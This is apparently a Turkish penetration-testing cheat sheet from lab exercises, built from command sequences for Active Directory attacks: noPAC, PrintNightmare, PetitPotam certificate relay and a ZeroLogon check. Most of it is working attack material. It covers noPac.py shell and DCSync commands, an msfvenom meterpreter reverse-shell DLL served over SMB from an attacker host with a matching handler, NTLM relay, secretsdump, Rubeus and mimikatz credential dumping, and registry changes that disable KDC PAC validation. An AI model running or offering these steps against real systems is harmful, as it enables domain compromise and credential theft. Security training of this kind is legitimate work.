# noPAC 
---

### Hedef Kontrolü
```
nxc smb 192.168.0.239 -u nopac -p 'P@ssw0rd_OxsiuM_2026!' -M nopac

python3 noPac.py warzone.oxsium.local/Administrator:'sako2005!' -dc-ip 192.168.0.239 -use-ldap -dump -use-vss
```

### LDAP Ortam Ayarları
```
# KrbtgtFullPacSignature (İmza Doğrulamasının Kapatılması)
New-ItemProperty -Path "HKLM:\System\CurrentControlSet\Services\Kdc" -Name "KrbtgtFullPacSignature" -Value 0 -PropertyType DWORD -Force

# PacRequestorEnforcement (Uyumluluk Doğrulamasının Kapatılması)
New-ItemProperty -Path "HKLM:\System\CurrentControlSet\Services\Kdc" -Name "PacRequestorEnforcement" -Value 0 -PropertyType DWORD -Force

# Restart-Service Kdc -Force (Değişikliklerin Uygulanması)
Restart-Service Kdc -Force
```


================================================================================================================================================================================================================================================================================================================================================================================
### Bilgisayar Hesabı Ekleme
```
Import-Module .\PowerView.ps1
New-DomainComputer -ComputerName "OXS-NOPAC" -UserPassword "ComputerPass123!" -Verbose
```

### Domain Controller Adını Arama
```
ldapsearch -x -H ldap://192.168.0.239 -D "Administrator@warzone.oxsium.local" -w 'sako2005!' -b "DC=warzone,DC=oxsium,DC=local" '(&(objectClass=computer))' | grep 'Domain Controller'

[WIN-WARZONE], Domain Controllers, warzone.oxsium.local
   DC Adı

PowerView
Get-DomainController
```

### CVE-2021-42278 (sAMAccountName Sahteciliği)
```
# ADSI
$newComputer.Put("sAMAccountName", "WIN-WARZONE")
$newComputer.SetInfo()

# AD Modülü ile
Set-ADComputer -Identity "OXS-TEST-20" -SamAccountName "DC01"

# sAMAccountName Kontrolü
Get-ADComputer -Filter "Name -eq 'OXS-TEST-20'" | Select-Object Name, SamAccountName
```

### CVE-2021-42287 (KDC Kimlik Taklidi)
```
python3 getTGT.py 'warzone.oxsium.local/WIN-WARZONE:ComputerPass123'
```

### Bilgisayar Adını Tekrar Değiştirme
```
# AD Modülü Olmadan
$dn = "CN=WIN-WARZONE,CN=Computers,DC=lab,DC=local"
$pc = [ADSI]"LDAP://$dn"
$pc.Put("sAMAccountName", "OXS-ROGUE")
$pc.SetInfo()

# AD Modülü ile
Set-ADComputer -Identity "WIN-WARZONE" -SamAccountName "OXS-ROGUE"

# sAMAccountName Kontrolü
Get-ADComputer -Filter "Name -eq 'WIN-WARZONE'" | Select-Object Name, SamAccountName
```

---

# noPAC CVE-2021-42278 (sAMAccountName Spoofing) CVE-2021-42287 (TGT Misinterpretation)
```
nxc smb 192.168.0.239 -u nopac -p 'P@ssw0rd_OxsiuM_2026!' -M nopac

Get-ADDomainController | Select-Object Name, IPv4Address

# Yama Sürümü Kontrolü
Get-HotFix | Where-Object {$_.HotFixID -match "KB5008380" -or $_.HotFixID -match "KB5008602"}
Not: Eğer bu komut hiçbir sonuç döndürmüyorsa, sistem büyük olasılıkla zafiyetlidir (vulnerable).

# noPAC için tarama
sudo python3 scanner.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 -use-ldap

# noPAC Çalıştırarak Kabuk (Shell) Alma
sudo python3 noPac.py INLANEFREIGHT.LOCAL/forend:Klmcargo2 -dc-ip 172.16.5.5  -dc-host ACADEMY-EA-DC01 -shell --impersonate administrator -use-ldap

# Yerleşik Yönetici Hesabı için noPAC ile DCSync
sudo python3 noPac.py INLANEFREIGHT.LOCAL/forend:Klmcargo2 -dc-ip 172.16.5.5  -dc-host ACADEMY-EA-DC01 --impersonate administrator -use-ldap -dump -just-dc-user INLANEFREIGHT/administrator
```

# PrintNightmare (CVE-2021-1675 ve CVE-2021-34527)
```
git clone https://github.com/cube0x0/CVE-2021-1675.git

# Servisin kontrol edilmesi (PowerShell):
Get-Service -Name Spooler

# rpcdump.py aracılığıyla kontrol:
rpcdump.py @172.16.5.150 | egrep 'MS-RPRN|MS-PAR'

# Tarayıcı kullanımı: CME (CrackMapExec)
crackmapexec smb 172.16.5.150 -u 'user' -p 'pass' -M printnightmare

# Zararlı DLL oluşturulması (msfvenom):
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=172.16.5.225 LPORT=8080 -f dll > backupscript.dll

sudo smbserver.py -smb2support CompData /path/to/backupscript.dll
sudo smbserver.py -smb2support -user user -password pass CompData /path/
SMB Paylaşımı kurulması: Hedef sunucunun bu DLL'i yükleyebilmesi için yerelde anonim bir paylaşım oluşturulmalıdır (örneğin impacket-smbserver ile).

# Msfconsole
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 172.16.5.225
set LPORT 8080
run

# İstismar (Exploitation)
sudo python3 CVE-2021-1675.py inlanefreight.local/forend:Klmcargo2@172.16.5.5 '\\172.16.5.225\CompData\backupscript.dll'
```

# PetitPotam (MS-EFSRPC) CVE-2021-36942
```
# ntlmrelayx.py Başlatma
sudo ntlmrelayx.py -debug -smb2support --target http://ACADEMY-EA-CA01.INLANEFREIGHT.LOCAL/certsrv/certfnsh.asp --adcs --template DomainController

# PetitPotam.py Çalıştırma
python3 PetitPotam.py 172.16.5.225 172.16.5.5

# DC01 için Base64 Kodlu Sertifika Yakalama
sudo ntlmrelayx.py -debug -smb2support --target http://ACADEMY-EA-CA01.INLANEFREIGHT.LOCAL/certsrv/certfnsh.asp --adcs --template DomainController

# gettgtpkinit.py Kullanarak TGT Talep Etme
python3 /opt/PKINITtools/gettgtpkinit.py INLANEFREIGHT.LOCAL/ACADEMY-EA-DC01\$ -pfx-base64
export KRB5CCNAME=dc01.ccache

secretsdump.py -just-dc-user INLANEFREIGHT/administrator -k -no-pass "ACADEMY-EA-DC01$"@ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL
klist

crackmapexec smb 172.16.5.5 -u administrator -H 88ad09182de639ccc6579eb0849751cf

# getnthash.py ile Kendimiz İçin TGS Talebi Gönderme
python /opt/PKINITtools/getnthash.py -key 70f805f9c91ca91836b670447facb099b4b2b7cd5b762386b3369aa16d912275 INLANEFREIGHT.LOCAL/ACADEMY-EA-DC01$

# Domain Controller NTLM Hash'i ile DCSync Yapma
secretsdump.py -just-dc-user INLANEFREIGHT/administrator "ACADEMY-EA-DC01$"@172.16.5.5 -hashes aad3c435b514a4eeaad3b935b51304fe:313b6f423cd1ee07e91315b4919fb4ba

# DC01$ Makine Hesabı ile TGT Talep Etme ve PTT Uygulama
.\Rubeus.exe asktgt /user:ACADEMY-EA-DC01$ /certificate:MIIStQIBAzC...SNIP...IkHS2vJ51Ry4= /ptt

# Mimikatz ile DCSync Yapma
mimikatz # lsadump::dcsync /user:inlanefreight\krbtgt
```

# ZeroLogon ( CVE-2020-1472 )
```
python3 zero_logon_checker.py WIN-WARZONE 192.168.0.239
```
